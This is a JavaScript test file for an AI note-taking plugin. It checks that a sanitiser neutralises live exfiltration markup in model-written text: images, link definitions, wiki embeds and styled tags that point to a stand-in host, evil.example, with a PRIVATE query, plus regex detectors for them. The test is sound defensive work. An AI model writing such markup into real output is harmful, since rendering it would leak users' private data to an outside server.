// Whole-note egress check (review round 2, item 9): every model-written field of a topic note, a root note with a plan block, a chat
// edit and an annotation holds a picture, a cut picture, a link definition, a web wiki embed and a styled tag; on the FINISHED text no
// live address nobody gave remains. No Obsidian: the detector reads the text the way the guard's rules do.
const { test } = require('node:test');
const assert = require('node:assert/strict');
const { load, loadSource } = require('./support-replay.cjs');

const { AiTaskService } = load('core/ai-task-service.ts');
const { noteBody } = load('core/repository-note-body.ts');
const { visualReferencesMarkdown } = load('ai/result-utils.ts');
const { guardEditedRange, mediaGiven } = loadSource(`export * from './ai/markdown-neutralize';`, { obsidian: {} });
const { planBatch, applyChanges } = load('experiences/markdown-context/annotations/model.ts');
const Plan = loadSource(`export * from "./core/research-plan-block";`);

const EVIL = 'https://evil.example/?q=PRIVATE';
const GIVEN = 'https://docs.example/chart.png';
// The five forms, one string each field can hold: a picture, a cut picture with its definition, a web wiki embed, a styled tag.
const bad = tag => [`![${tag}](${EVIL})`, `==![${tag}](x==.png)\n\n[${tag}]: ${EVIL}`, `![[${EVIL}]]`, `<span style="background:url(${EVIL})">${tag}</span>`, `[${tag}]: ${EVIL}`, `[${tag}]:\n${EVIL}`].join('\n\n');

/** The live forms a finished text may not hold: a picture, an embed, a tag or a definition with the evil address. */
function leaks(text) {
  const found = [];
  const lines = text.split('\n');
  lines.forEach((line, index) => {
    if (/(?<!\\)!\[[^\n]*evil\.example/.test(line)) found.push(`picture: ${line}`);
    if (/(?<!\\)!\[\[[^\]\n]*evil\.example/.test(line)) found.push(`embed: ${line}`);
    if (/<(?!​)[A-Za-z][^>\n]*evil\.example/.test(line)) found.push(`tag: ${line}`);
    if (/(?<![\\\w])\]:[ \t]*<?[^\n]*evil\.example/.test(line) && /\[[^\]\n]*\]:/.test(line.replace(/\\\]:/g, ''))) found.push(`definition: ${line}`);
    if (/(?<!\\)\]:[ \t]*$/.test(line) && /evil\.example/.test(lines.slice(index + 1).find(next => next.trim()) ?? '')) found.push(`definition on next line: ${line}`);
  });
  return found;
}
const noLeak = (text, what) => assert.deepEqual(leaks(text), [], what);

test('a topic note: every model field of a run with documents leaves no live ungiven address', async () => {
  const reply = JSON.stringify({
    summary: bad('s'), detail: bad('d'), preview: bad('p'),
    suggestions: [{ title: `![t](${EVIL}) <span style="background:url(${EVIL})">t</span> ![[${EVIL}]]`, task: bad('k'), contribution: bad('c') }],
    visualReferences: [
      { title: bad('v'), imageUrl: GIVEN, sourceUrl: 'https://s.example/', description: bad('x'), palette: [bad('pal')], formula: bad('f') },
      { title: 'ok', imageUrl: GIVEN, sourceUrl: 'https://s.example/', description: bad('y'), palette: [], formula: '' },
      { title: 'cut', imageUrl: `x_(a).png`, sourceUrl: 'https://s.example/', description: `\n\n[cut]: ${EVIL}`, palette: [], formula: '' }
    ]
  });
  const runtime = { runTask: async () => reply };
  const service = new AiTaskService({
    pluginDirectory: () => '/plugin', language: () => 'en', defaultReasoning: () => 'low', exchangeLoggingEnabled: () => false,
    codexRuntime: () => runtime, claudeRuntime: () => runtime
  });
  const context = {
    title: 'Topic', summary: 'Sum', rules: '', detail: '', task: 'Do the task', ancestors: '', sourceContext: '', mode: 'task',
    researchMode: 'local', researchDepth: 'fast', visualMode: 'off', notePreview: true, referenceDelivery: 'direct',
    referenceGroups: [{ id: 'g', name: 'g', location: 'l', documents: [{ path: 'a.md', title: 'A', content: `Chart: ![c](${GIVEN})` }] }]
  };
  const result = await service.askModel(context, 'gpt-6-luna', 'low');
  const finished = noteBody('Topic', result.summary, 'en', '', '', result.preview ?? '', result.detail, visualReferencesMarkdown(result.visualReferences, 'en'));
  noLeak(finished, 'topic note');
  for (const field of [result.summary, result.detail, result.preview ?? '', ...result.suggestions.flatMap(item => [item.title, item.task, item.contribution])]) noLeak(field, 'a field');
  assert.ok(result.detail.includes(`!\u200b[[${EVIL}`), 'a web wiki embed is written as text');
  assert.ok(finished.includes('evil.example'), 'the text is still there, only dead');
});

test('a root note with a plan block: every plan field leaves no live ungiven address', () => {
  const tree = [{ id: 'r', title: 'Root' }, { id: 'a', title: 'Leaf' }];
  const names = { link: id => `Notes/${id}|${tree.find(x => x.id === id).title}`, resolve: target => tree.find(x => `Notes/${x.id}|${x.title}` === target)?.id };
  const card = id => ({ id, question: bad('q'), points: [bad('p1'), `[p]: ${EVIL}`], needs: [], ask: bad('ask'), links: [] });
  const plan = {
    assumptions: [{ name: 'Area', value: bad('v'), from: 'editor' }, { name: `N ![x](${EVIL})`, value: `[n]: ${EVIL}`, from: 'user' }],
    figures: [{ name: bad('fig'), owner: 'a' }], common: bad('common'), cards: [card('a')]
  };
  const lines = Plan.planBlockLines(plan, 'r', { isRoot: true, names, language: 'en', usable: () => true });
  const merged = Plan.mergePlanBlock([], plan, 'r', { isRoot: true, names, language: 'en', usable: () => true });
  noLeak(lines.join('\n'), 'plan block lines');
  noLeak(merged.join('\n'), 'merged plan block');
  const again = Plan.mergePlanBlock(['> [!note]- Plan', '> **Points**', '> - old'], plan, 'a', { isRoot: false, names, language: 'en', usable: () => true });
  noLeak(again.join('\n'), 'plan block merged into an existing one');
  assert.ok(!lines.some(line => /(?<!\\)\]:.*evil/.test(line)), 'no `]:` stays');
});

test('a chat edit of a user file: nothing the edit writes is live, and the picture the user has stays', () => {
  const mine = '![mine](https://mine.example/a.png)';
  const old = `Intro ${mine}\n\nend`;
  const put = bad('e');
  const at = old.indexOf('end');
  const next = old.slice(0, at) + put + old.slice(at + 3);
  const done = guardEditedRange(next, at, at + put.length, mediaGiven([old]), old);
  assert.notEqual(done, null);
  noLeak(done, 'chat edit');
  assert.ok(done.startsWith(`Intro ${mine}`), 'the user picture stays');
});

test('an annotation result: nothing the replacement writes is live', () => {
  const doc = 'Alpha one.\n\nOther text.';
  const target = { id: 't1', kind: 'text', from: 0, to: 10, original: 'Alpha one.', annotations: [{ id: 'a1', quote: 'Alpha one.', instruction: 'x' }] };
  const outcome = planBatch(doc, [target], [{ target: 't1', status: 'ok', replacement: bad('n') }], () => ({ from: 0, to: 10 }), undefined, new Set());
  const finished = applyChanges(doc, outcome.changes);
  assert.equal(outcome.applied.length, 1);
  noLeak(finished, 'annotation');
});
